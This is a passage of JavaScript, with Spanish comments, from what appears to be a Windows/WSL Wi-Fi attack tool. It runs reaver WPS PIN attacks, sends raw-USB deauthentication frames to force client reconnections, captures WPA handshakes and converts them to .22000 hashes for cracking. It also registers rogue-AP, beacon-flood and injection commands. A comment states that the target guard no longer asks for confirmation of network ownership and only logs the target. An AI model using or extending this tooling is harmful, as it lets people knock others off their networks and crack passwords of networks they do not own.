    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    const cl = (r && r.clients) || [];
    if (cl.length) {
      // Fusiona los clientes de Linux en el mismo estado que usa la tabla
      // (_clientCounts por BSSID), como la medición pasiva de Windows.
      const byB = new Map();
      cl.forEach(c => {
        const k = String(c.bssid || '').toUpperCase();
        if (!k || k === '00:00:00:00:00:00' || k === '(NOT ASSOCIATED)') return;
        const arr = byB.get(k) || [];
        if (!arr.includes(c.mac)) arr.push(c.mac);
        byB.set(k, arr);
      });
      window._clientCounts = window._clientCounts || {};
      const stamp = Date.now();
      byB.forEach((macs, k) => { window._clientCounts[k] = { clients: macs, seconds: secs, route: 'linux', measuredAt: stamp }; });
      renderRowsKeepSelection(lastNets);
      refreshSabClients();
      log('[linux] ' + byB.size + ' red(es) con clientes fusionadas en la tabla.', 'ok');
    }
    cl.slice(0, 20).forEach(c => log('[linux] cliente ' + c.mac + ' en ' + (c.bssid || '?') + ' · ' + c.frames + ' tramas · ' + c.signal + ' dBm', 'info'));
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};

window.linuxReaverAttack = async function () {
  const bssid = (typeof getSelectedBssid === 'function' ? getSelectedBssid() : '') || (($('aic-bssid') || {}).value || '').trim();
  if (!bssid) { linuxSetStatus('Selecciona una red primero (Escanear).'); return false; }
  const ch = (typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0;
  const pin = (($('linux-reaver-pin') || {}).value || '').trim();
  const pixie = !!($('linux-reaver-pixie') || {}).checked;
  const secs = parseInt((($('linux-reaver-secs') || {}).value), 10) || 90;
  linuxSetStatus('reaver en curso (' + secs + ' s' + (pixie ? ', Pixie' : '') + ') contra ' + bssid + '…');
  log('[linux] reaver ' + bssid + ' canal ' + (ch || 'auto') + ' ' + secs + 's' + (pixie ? ' -K 1' : '') + (pin ? ' PIN ' + pin.replace(/\d/g, '*') : ''), 'warn');
  const stopBtn = $('aic-wps-stop');
  window._aicWpsLoopBusy = true;
  if (stopBtn) stopBtn.disabled = false;
  try {
    await ensureLinuxAntenna();
    const desired = await linuxCurrentAntenna();
    let r = await window.__invoke('linux_reaver', { bssid, channel: ch, pin: pin || null, pixie, seconds: secs });
    if (!r.success && desired === LINUX_AIC && linuxAntennaUnavailable(r) && ch > 0 && ch <= 14) {
      await linuxFallBackToRt73('AIC no usable en reaver');
      r = await window.__invoke('linux_reaver', { bssid, channel: ch, pin: pin || null, pixie, seconds: secs });
    }
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    if (r && r.pin) log('[linux] PIN: ' + r.pin, 'ok');
    if (r && r.psk) log('[linux] PSK: ' + r.psk, 'ok');
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  } finally {
    window._aicWpsLoopBusy = false;
    if (stopBtn) stopBtn.disabled = true;
  }
};

window.aicMon = async function () {
  const out = $('aic-result');
  const set = (m) => { if (out) out.textContent = m; };
  const freqs = ((($('aic-mon-freqs') || {}).value) || '').trim() || '2412,2437,5180';
  const secs = parseInt(($('aic-mon-secs') || {}).value, 10) || 10;
  const ssid = ((($('aic-ssid') || {}).value) || '').trim();
  if (window._aicBusy) { set('⚠️ Captura AIC en curso; no se lanza otra en paralelo.'); log('[aic] monitor: _aicBusy', 'warn'); return false; }
  window._aicCancelRequested = false; // acción manual
  set('Monitor RX AIC: rebind WinUSB (UAC), captura pasiva, pcap y restauración del vendor. No transmite.');
  log('[aic] monitor RX: ' + freqs + ' MHz · ' + secs + ' s/canal · acepta el UAC…', 'warn');
  window._aicBusy = true; // B4: el nuevo botón también reserva la radio
  try {
    const r = await window.__invoke('aic_mon_capture', { freqs, seconds: secs, ssid: ssid || null });
    set(((r && r.success) ? '✅ ' : '⚠️ ') + ((r && r.message) || 'sin mensaje'));
    log('[aic] ' + ((r && r.message) || 'sin mensaje'), (r && r.success) ? 'ok' : 'warn');
    if (r && r.hash22000) log('[aic] .22000: ' + r.hash22000, 'info');
    return !!(r && r.success);
  } catch (e) {
    set('❌ ' + e);
    log('[aic] monitor: ' + e, 'error');
    return false;
  } finally {
    window._aicBusy = false;
    window._aicLastCaptureEnd = Date.now();
  }
};
window.usbRawDeauth = async function () {
  const bssidInput = $('usbraw-bssid');
  let bssid = bssidInput && bssidInput.value.trim();
  if (!bssid) bssid = getSelectedBssid();
  if (!bssid) { log('[usbraw] Deauth: selecciona un objetivo del escaneo o escribe el BSSID.', 'warn'); return false; }
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || (selectedChannel() || 11);
  const count = parseInt(($('usbraw-deauth-count') || {}).value, 10) || 10;
  const bx = $('usbraw-bssid'); if (bx && !bx.value) bx.value = bssid;
  log('[usbraw] Deauth x' + count + ' → ' + bssid + ' canal ' + chan, 'warn');
  try {
    const r = await window.usbRawShow(await window.__invoke('usb_raw_deauth', { bssid, channel: chan, count }));
    log('[usbraw] deauth: ' + r.message, r.success ? 'ok' : 'warn');
    if (r.success) log('Deauth enviados. El cliente se reconectará → captura el handshake con la captura Npcap (paso B).', 'info');
    return r.success;
  } catch (e) {
    log('[usbraw] deauth: ' + e, 'error');
    return false;
  }
};

// ── Ataque deauth completo en un clic (ciclo con UNA antena) ─────────────
// Estrategia realista con una sola RT3070:
//   1) Chip en WinUSB → deauth al objetivo (el cliente se reconecta en 2-5 s)
//   2) Revertir a netr28ux (restore_netr28ux.ps1) — la antena vuelve a ser WiFi
//   3) La reconexión del cliente llega durante/tras el restore → captura Npcap
// El usuario debe lanzar la captura Npcap (paso B) justo después del deauth.
// NOTA: mientras el chip está en WinUSB, Npcap NO ve la antena. El deauth dura
// ~2 s y el restore ~5 s: la ventana de captura es la reconexión posterior.
window.usbRawAttackCycle = async function () {
  const bssidInput = $('usbraw-bssid');
  let bssid = bssidInput && bssidInput.value.trim();
  if (!bssid) bssid = getSelectedBssid();
  if (!bssid) { log('[ciclo] Selecciona un objetivo del escaneo.', 'warn'); return false; }
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || (selectedChannel() || 11);
  const count = parseInt(($('usbraw-deauth-count') || {}).value, 10) || 10;
  const bx = $('usbraw-bssid'); if (bx && !bx.value) bx.value = bssid;
  const line = $('usbraw-status');
  const setSt = (t, ok) => { if (line) { line.textContent = 'Chip USB: ' + t; line.className = 'wiz-status' + (ok ? ' ok' : ' warn'); } };

  setAttackRunning(true, 'Ciclo deauth USB en curso…');
  try {
    // 1) Estado + init (por si no estaba)
    log('[ciclo] 1/4 Verificando chip WinUSB…', 'info');
    const st = await window.__invoke('usb_raw_status');
    if (!st.success) {
      log('[ciclo] Chip no accesible: ' + st.message, 'error');
      setSt('❌ ' + st.message, false);
      return false;
    }
    log('[ciclo] 2/4 Init radio (sin kick) + canal ' + chan + '…', 'info');
    const ini = await window.__invoke('usb_raw_init', { channel: chan });
    if (!ini.success) { log('[ciclo] Init falló: ' + ini.message, 'error'); setSt('❌ init', false); return false; }
    log('[ciclo] 3/4 Deauth x' + count + ' → ' + bssid, 'warn');
    const de = await window.__invoke('usb_raw_deauth', { bssid, channel: chan, count });
    log('[ciclo] ' + de.message, de.success ? 'ok' : 'warn');
    window.usbRawShow(de);
    if (!de.success) { setSt('⚠️ deauth falló', false); return false; }

    // 2) Aviso claro: AHORA capturar (el handshake llega al aire ya)
    setSt('✅ deauth enviado — LANZA CAPTURA (paso B) ahora', true);
    log('[ciclo] 4/4 AHORA: pulsa «Capturar (paso B)» en menos de 5 s — el cliente se está reconectando.', 'warn');
    log('[ciclo] Cuando acabes, restaura la antena: driver_re/usb_tx/restore_netr28ux.ps1 (admin).', 'info');
    return true;
  } catch (e) {
    log('[ciclo] error: ' + e, 'error');
    return false;
  } finally {
    setAttackRunning(false);
  }
};

// ── Sniff + Handshake con UNA sola antena (RX por USB crudo) ─────────────
// El chip WinUSB ahora TAMBIÉN escucha (EP 0x81, port del path RX rt2x00usb).
// Igual que en Linux (WSL2): deauth y captura con el MISMO chip, sin rebinds.
window.usbRawSniff = async function (secs) {
  const s = secs || parseInt(($('usbraw-sniff-secs') || {}).value, 10) || 30;
  // Regla 8: hereda el canal del AP escaneado (input manual > AP seleccionado).
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || selectedChannel() || 11;
  log('[sniff] Escuchando ' + s + 's en canal ' + chan + ' (RX por USB crudo)…', 'info');
  const line = $('usbraw-status');
  if (line) { line.textContent = 'Chip USB: 🎧 init radio (sin kick) + escuchando ' + s + 's…'; }
  try {
    // El sniff exige radio ON + canal: init previo SIEMPRE. init_radio no
    // kickea FIRMWARE(8); si el MCU está muerto devuelve error accionable.
    const ini = await window.__invoke('usb_raw_init', { channel: chan });
    if (!ini.success) {
      log('[sniff] init: ' + ini.message, 'error');
      if (line) { line.textContent = 'Chip USB: ❌ ' + ini.message; line.className = 'wiz-status warn'; }
      return null;
    }
    const r = await window.usbRawShow(await window.__invoke('usb_raw_sniff', { durationSecs: s, channel: chan }));
    log('[sniff] ' + r.message, r.success ? 'ok' : 'warn');
    return r;
  } catch (e) {
    log('[sniff] ' + e, 'error');
    return null;
  }
};

// ── E0-11: ESCUCHA LARGA SOSTENIDA (≥5 min, cancelable, restore al cierre) ──
// Diferencia con usbRawSniff (corto, síncrono): corre en BACKGROUND vía
// usb_raw_sniff_bg → eventos attack-progress con PROGRESS cada 10 s (barra de
// frames/KB), cancelable con ■ Detener (cancel_attack mata el child) y
// watchdog secs+30 en el backend. Al cerrar restaura la antena a WiFi normal
// (checkbox) y lo VERIFICA con detect_adapters — sin éxito simulado (regla 2).
window.usbRawSniffLong = async function () {
  const s = parseInt(($('usbraw-long-secs') || {}).value, 10) || 300;
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || selectedChannel() || 11;
  if (s < 60) { log('[escucha-larga] Mínimo 60 s; para la evidencia E0-11 usa ≥300 s (5 min).', 'warn'); return false; }
  if (!claimAttack('usb_sniff_long')) return false;
  showProgress(true);
  updateProgress(2, 'Preparando escucha sostenida…');
  setAttackRunning(true, `Escucha sostenida ${s}s (canal ${chan}) — ■ Detener cancela`);
  const line = $('usbraw-status');
  const setSt = (t, ok) => { if (line) { line.textContent = 'Chip USB: ' + t; line.className = 'wiz-status' + (ok ? ' ok' : ' warn'); } };
  try {
    setSt('init radio (sin kick)…', false);
    const ini = await window.__invoke('usb_raw_init', { channel: chan });
    if (!ini.success) {
      log('[escucha-larga] init: ' + ini.message, 'error');
      setSt('❌ ' + ini.message, false);
      return false;
    }
    setSt(`escuchando 0/${s}s en canal ${chan}…`, false);
    log(`[escucha-larga] Escuchando ${s}s en canal ${chan} por USB crudo (background, cancelable)…`, 'info');
    const r = await window.__invoke('usb_raw_sniff_bg', { durationSeconds: s, channel: chan });
    window.usbRawShow(r);
    log('[escucha-larga] ' + r.message, r.success ? 'ok' : 'warn');
    if (r.success) {
      setSt('✅ ' + r.message, true);
      const m = (r.output || '').match(/Capturados \d+ frames → (.+\.pcap)/);
      if (m) {
        const conv = $('convert-native-pcap');
        if (conv) conv.value = m[1].trim();
        log('[escucha-larga] pcap listo para convertir → ' + m[1].trim(), 'ok');
      }
    } else {
      setSt('⚠️ ' + r.message, false);
    }
    return r.success;
  } catch (e) {
    log('[escucha-larga] ' + e, 'error');
    setSt('❌ ' + e, false);
    return false;
  } finally {
    if (currentAttackId === 'usb_sniff_long') currentAttackId = null;
    setAttackRunning(false);
    const rc = $('usbraw-restore-onclose');
    if (rc && rc.checked) await window.usbRawRestore();
  }
};

// Restaura la antena a WiFi normal (rebind netr28ux, UAC) y VERIFICA el
// resultado con detect_adapters en polling (hasta 150 s). Devuelve true solo
// cuando la antena es visible de nuevo para el stack WiFi.
window.usbRawRestore = async function () {
  log('[restore] Restaurando antena a WiFi normal (driver netr28ux — se pedirá UAC)…', 'info');
  try {
    const r = await window.__invoke('usb_raw_restore');
    log('[restore] ' + r.message, r.success ? 'warn' : 'error');
    if (!r.success) return false;
    for (let i = 1; i <= 30; i++) {
      await new Promise(res => setTimeout(res, 5000));
      try {
        const d = await window.__invoke('detect_adapters');
        const hit = (d.adapters || []).find(a =>
          /3070|RT30/i.test(`${a.chipset_key || ''} ${a.chipset || ''} ${a.name || ''}`));
        if (hit) {
          log(`[restore] ✅ Antena visible de nuevo como WiFi: ${hit.name} (${hit.status}) — verificado con detect_adapters`, 'ok');
          window._usbAlive = false; // ya NO está en WinUSB crudo
          renderHero();
          return true;
        }
      } catch { /* polling: sigue intentando */ }
      if (i % 6 === 0) log(`[restore] esperando rebind… ${i * 5}s`, 'info');
    }
    log('[restore] ⚠️ La antena NO volvió a aparecer en 150 s (¿UAC rechazado?). Manual: driver_re/usb_tx/restore_netr28ux_run.ps1 como admin.', 'warn');
    return false;
  } catch (e) {
    log('[restore] ' + e, 'error');
    return false;
  }
};

// Flujo completo con UNA antena: deauth + captura del handshake del mismo chip.
window.usbRawHandshake = async function () {
  const bssidInput = $('usbraw-bssid');
  let bssid = bssidInput && bssidInput.value.trim();
  if (!bssid) bssid = getSelectedBssid();
  if (!bssid) { log('[handshake] Selecciona objetivo del escaneo.', 'warn'); return false; }
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || (selectedChannel() || 11);
  const bx = $('usbraw-bssid'); if (bx && !bx.value) bx.value = bssid;
  const line = $('usbraw-status');
  const setSt = (t, ok) => { if (line) { line.textContent = 'Chip USB: ' + t; line.className = 'wiz-status' + (ok ? ' ok' : ' warn'); } };
  setAttackRunning(true, 'Handshake USB (una antena)…');
  try {
    setSt('verificando chip…', false);
    const st = await window.__invoke('usb_raw_status');
    if (!st.success) { log('[handshake] ' + st.message, 'error'); setSt('❌ ' + st.message, false); return false; }

    setSt('init radio (sin kick)…', false);
    const ini = await window.__invoke('usb_raw_init', { channel: chan });
    if (!ini.success) { log('[handshake] init: ' + ini.message, 'error'); setSt('❌ ' + ini.message, false); return false; }

    // Lanzar sniff EN PARALELO (hilo del binario), luego deauth, luego esperar
    setSt('lanzando RX en paralelo…', false);
    const sniffPromise = window.__invoke('usb_raw_sniff', { durationSecs: 25, channel: chan });
    await new Promise(r => setTimeout(r, 1500)); // RX listo

    setSt('deauth x10…', false);
    const de = await window.__invoke('usb_raw_deauth', { bssid, channel: chan, count: 10 });
    log('[handshake] deauth: ' + de.message, de.success ? 'ok' : 'warn');

    setSt('esperando EAPOL (25s)…', true);
    log('[handshake] Esperando reconexión del cliente — EAPOL llegará por el mismo chip…', 'info');
    const sn = await sniffPromise;
    window.usbRawShow(sn);
    if (sn && sn.success) {
      // Auto-conversión (decisión 2026-10-01): pcap → .22000 en el mismo flujo,
      // con el hash prellenado en el crackeador. Sin EAPOL = fallo honesto.
      const m = (sn.message || '').match(/(?:pcap: |→\s*)(.+\.pcap)/);
      if (!m) {
        setSt('⚠️ captura sin ruta de pcap', false);
        return false;
      }
      const pcapPath = m[1];
      const conv = $('convert-native-pcap'); if (conv) conv.value = pcapPath;
      setSt('convirtiendo a .22000…', false);
      log('[handshake] Captura lista. Auto-conversión pcap → .22000…', 'ok');
      let convOk = false;
      try {
        const c = await window.__invoke('pcap_to_22000', { pcapPath });
        (c.messages || []).forEach(mm => log('[convert] ' + mm, 'info'));
        if (c.success && c.hash_count > 0) {
          convOk = true;
          markMaterialOrigin(c.output_file, bssid, '');
          const cx = $('crack-hash'); if (cx) cx.value = c.output_file;
          const ih = $('insp-hash'); if (ih) ih.value = c.output_file;
          setSt('✅ .22000 listo: ' + c.hash_count + ' hash(es) — pulsa Crackear', true);
          log('[handshake] Hash listo: ' + c.output_file + ' · siguiente paso: «Crackear» (o Inspeccionar).', 'ok');
        } else {
          setSt('⚠️ captura sin PMKID/EAPOL', false);
          log('[handshake] Sin PMKID/EAPOL: repite — el cliente debe reconectar (deauth) en el canal del AP.', 'warn');
        }
      } catch (e) {
        setSt('⚠️ conversión falló', false);
        log('[handshake] conversión: ' + e, 'error');
      }
      // Honesto: sin hash no hay éxito (el caller puede ignorarlo, pero el
      // retorno no debe afirmar lo contrario; revisión profunda 2026-12-10).
      return convOk;
    }
    setSt('⚠️ sin EAPOL capturado', false);
    return false;
  } catch (e) {
    log('[handshake] error: ' + e, 'error');
    return false;
  } finally {
    setAttackRunning(false);
  }
};

window.doAicWpsScan = async function () {
  if (!claimAttack('aic_wps_scan')) return false;
  showProgress(true);
  updateProgress(10, 'WPS por RX real AIC8800D80…');
  renderWashRows(null);
  try {
    // Frecuencias reales del último scan; si no hay, hacer scan_wifi real.
    let nets = Array.isArray(lastNets) ? [...lastNets] : [];
    if (!nets.length && window.__invoke) {
      const scan = await window.__invoke('scan_wifi');
      nets = (scan && scan.networks) || [];
    }
    const freqs = [...new Set(nets
      .map(n => (window.channelToFreqMhz ? window.channelToFreqMhz(parseInt(n.channel, 10) || 0) : 0))
      .filter(f => typeof f === 'number' && f > 0))].join(',');
    if (!freqs) { log('AIC WPS: no hay canales reales en scan; escanea redes primero.', 'warn'); return false; }
    const entries = await window.__invoke('aic_wps_scan', { freqs });
    const list = Array.isArray(entries) ? entries : [];
    mergeWpsEntries(list);
    const unlocked = list.filter(e => e.wps_version && !e.wps_locked).length;
    const pinCount = list.filter(e => { const d = wpsDetail(e); return d.hasPin && !e.wps_locked; }).length;
    log('AIC WPS: ' + list.length + ' router(s); ' + unlocked + ' abierta(s)'
      + (pinCount ? '; ' + pinCount + ' con PIN (etiqueta/teclado/pantalla)' : '')
      + '; locked/abierta por WPS IE real.', list.length ? 'ok' : 'warn');
    list.forEach(e => {
      const d = wpsDetail(e);
      const w = 'WPS ' + (e.wps_version || '?') + (d.methods ? ' · ' + d.methods : '')
        + (d.state ? ' · ' + d.state : '') + (e.wps_locked ? ' · LOCKED' : '');
      log(' ' + e.bssid + ' CH' + (e.channel || '?') + ' ' + w + ' ' + (e.essid || ''), e.wps_locked ? 'warn' : 'info');
    });
    flowResult(list.length ? `WPS AIC: ${list.length} red(es)${unlocked ? ` · ${unlocked} abierta(s)` : ' · todas con bloqueo'}${pinCount ? ` · ${pinCount} con PIN` : ''}` : 'AIC WPS: no se vieron IEs WPS en los canales reales del scan.');
    return list;
  } catch (e) {
    log('AIC WPS ERROR: ' + e, 'error');
    renderWashRows([]);
    return false;
  } finally {
    if (currentAttackId === 'aic_wps_scan') currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.doWpsScanAny = async function () {
  try {
    const rep = await window.__invoke('detect_adapters');
    const roles = window.uifipillPickRoles((rep && rep.adapters) || []);
    if (window.uifipillIsAic(roles.any)) return await window.doAicWpsScan();
  } catch (e) { log('WPS adapters: ' + e, 'warn'); }
  return await window.doWashScan();
};

// ── Registro central de objetivo antes de TX (sin avisos de propiedad) ────────
// Ninguna vía TX evita `ensureAttackTargetAuthorized` (cont.60: ya no pide
// confirmación de propiedad; solo registra/loguea y exige BSSID). Defensa en
// profundidad sobre `window.__invoke`: cubre TODAS las vías UI/IA/legacy.
// Offline cracking NO se incluye. Los conjuntos conservan el nombre D19_*.
const D19_TARGETED_TX_COMMANDS = new Set([
  // AIC
  'aic_handshake', 'aic_deauth',
  // Npcap / aireplay / WPS / PMKID / handshake
  'deauth_inject', 'disassoc_inject', 'fakeauth_inject', 'arp_replay_inject',
  'chopchop_inject', 'cafe_latte_attack', 'fragment_inject',
  'pmkid_capture', 'pmkid_capture_bg', 'capture_handshake_bg',
  'capture_until_eapol', 'convert_assoc_pmkid',
  'wps_pbc_attack_bg',
  // Rogue / flood (objetivo puede ser `*` si no hay BSSID real)
  'beacon_flood', 'rogue_ap',
  // USB raw TX / PMKID / probes
  'usb_raw_assoc', 'usb_raw_deauth', 'usb_raw_tx_beacon',
  // WSL Linux TX/captura con posible deauth/PMKID/reaver
  'wsl_deauth', 'wsl_pmkid_capture',
]);
const D19_UNTARGETED_TX_COMMANDS = new Set([
  'injection_test', // prueba de inyección sin objetivo BSSID; se registra un objetivo sintético
  'aic_mon_capture', // también `window.aicMon`; doble guardia de registro
]);
// `interactive_inject` no requiere BSSID, pero pasa por el registro de objetivo.
D19_UNTARGETED_TX_COMMANDS.add('interactive_inject');

function d19Arg(a, names, fallback = '') {
  for (const n of names) {
    if (a && a[n] != null && String(a[n]).trim() !== '') return a[n];
  }
  return fallback;
}
function d19CommandTarget(cmd, a = {}) {
  const bssid = String(d19Arg(a, [
    'bssid', 'targetBssid', 'target_bssid', 'apBssid', 'ap_bssid', 'BSSID',
    'bssidFilter', 'bssid_filter', 'essidBssid',
  ], '')).trim();
  const ssid = String(d19Arg(a, [
    'ssid', 'essid', 'targetSsid', 'target_ssid', 'SSID', 'ESSID', 'name',
  ], '')).trim();
  const channel = parseInt(d19Arg(a, [
    'channel', 'ch', 'channelFilter', 'channel_filter', 'channelNumber',
  ], 0), 10) || 0;
  const freq = parseInt(d19Arg(a, ['freq', 'freqMhz', 'frequency', 'freq_mhz'], 0), 10) || 0;
  return { bssid, ssid, channel, freq, source: cmd };
}
function d19TargetedBssid(cmd, a) {
  const t = d19CommandTarget(cmd, a);
  if (t.bssid) return t.bssid;
  if (cmd === 'beacon_flood' || cmd === 'rogue_ap' || cmd === 'usb_raw_tx_beacon') return '*';
  return ''; // fail-closed: objetivo BSSID obligatorio para TX dirigido
}
function d19TargetedSsid(cmd, a) {
  const t = d19CommandTarget(cmd, a);
  if (t.ssid) return t.ssid;
  if (cmd === 'beacon_flood' || cmd === 'usb_raw_tx_beacon') return a?.essid || a?.name || '(sin SSID/ESSID)';
  if (cmd === 'rogue_ap') return a?.essid || '(AP falso)';
  const bssid = d19TargetedBssid(cmd, a);
  if (bssid && typeof lastNets !== 'undefined' && Array.isArray(lastNets)) {
    const n = lastNets.find(x => String(x?.bssid || '').toUpperCase() === String(bssid).toUpperCase());
    if (n && n.ssid) return n.ssid;
  }
  return '';
}

const D19_WSL_EXEC_TX_BINARIES = new Set([
  'aireplay-ng', 'mdk3', 'mdk4', 'airbase-ng', 'reaver', 'reaver-wps', 'bully', 'hcxdumptool',
]);
function d19BaseName(p) { return String(p || '').split(/[\\/]/).pop().replace(/\.(exe|bin)$/i, ''); }
function d19WslExecParts(a = {}) {
  const command = String(a.command || a.cmd || '');
  const args = Array.isArray(a.args) ? a.args.map(String) : [];
  return { command, args, flat: [command, ...args].join(' ') };
}
function d19WslExecLooksTx(a = {}) {
  const p = d19WslExecParts(a);
  const base = d19BaseName(p.command);
  if (D19_WSL_EXEC_TX_BINARIES.has(base)) return true;
  if ((base === '/bin/sh' || base === 'sh' || base === 'bash' || base === '/bin/bash')) {
    for (const bin of D19_WSL_EXEC_TX_BINARIES) if (p.flat.includes(bin)) return true;
  }
  return false;
}
function d19WslExecTarget(a = {}) {
  const p = d19WslExecParts(a);
  const flat = p.flat;
  const reMac = '((?:[0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2})';
  // Extracción best-effort; si no hay MAC se registra un objetivo sintético `*`.
  const macMatches = flat.match(new RegExp(reMac, 'g')) || [];
  const bssid = macMatches[0] || '*';
  let ssid = '';
  const ssidMatch = flat.match(/(?:-e|--essid)\s+(?:"([^"]+)"|'([^']+)'|(\S+))/i);
  if (ssidMatch) ssid = ssidMatch[1] || ssidMatch[2] || ssidMatch[3] || '';
  return { bssid, ssid: ssid || d19BaseName(p.command), source: 'wsl_exec' };
}

async function d19ConfirmUntargeted(cmd, label = cmd) {
  const keyBssid = '__UNTARGETED__';
  const keySsid = String(label || cmd);
  return window.ensureAttackTargetAuthorized({
    bssid: keyBssid, ssid: keySsid, source: cmd,
  });
}

function installD19InvokeGuard() {
  const original = window.__invoke;
  if (!original || original.__d19AttackGuard) return;
  async function guardedInvoke(cmd, args = {}, ...rest) {
    const name = String(cmd || '');
    const a = args || {};
    if (D19_TARGETED_TX_COMMANDS.has(name)) {
      const t = d19CommandTarget(name, a);
      const authorized = await window.ensureAttackTargetAuthorized({
        ...t,
        bssid: d19TargetedBssid(name, a),
        ssid: d19TargetedSsid(name, a),
        source: name,
      });
      if (!authorized) throw new Error('[safety] Bloqueado: objetivo TX sin BSSID válido');
    } else if (D19_UNTARGETED_TX_COMMANDS.has(name)) {
      const label = name === 'interactive_inject' ? 'aireplay interactive'
        : name === 'aic_mon_capture' ? 'captura AIC monitor (todas las tramas/frecuencias)'
          : name;
      if (!(await d19ConfirmUntargeted(name, label))) throw new Error('[safety] Bloqueado: acción sin objetivo BSSID válido');
    } else if (name === 'wsl_exec' && d19WslExecLooksTx(a)) {
      const wt = d19WslExecTarget(a);
      const authorized = await window.ensureAttackTargetAuthorized(wt);
      if (!authorized) throw new Error('[safety] Bloqueado: wsl_exec TX sin objetivo BSSID válido');
    }
    return await original.call(this, name, args, ...rest);
  }
  guardedInvoke.__d19AttackGuard = true;
  window.__invoke = guardedInvoke;
}
installD19InvokeGuard();

_restorePersistedLogs();
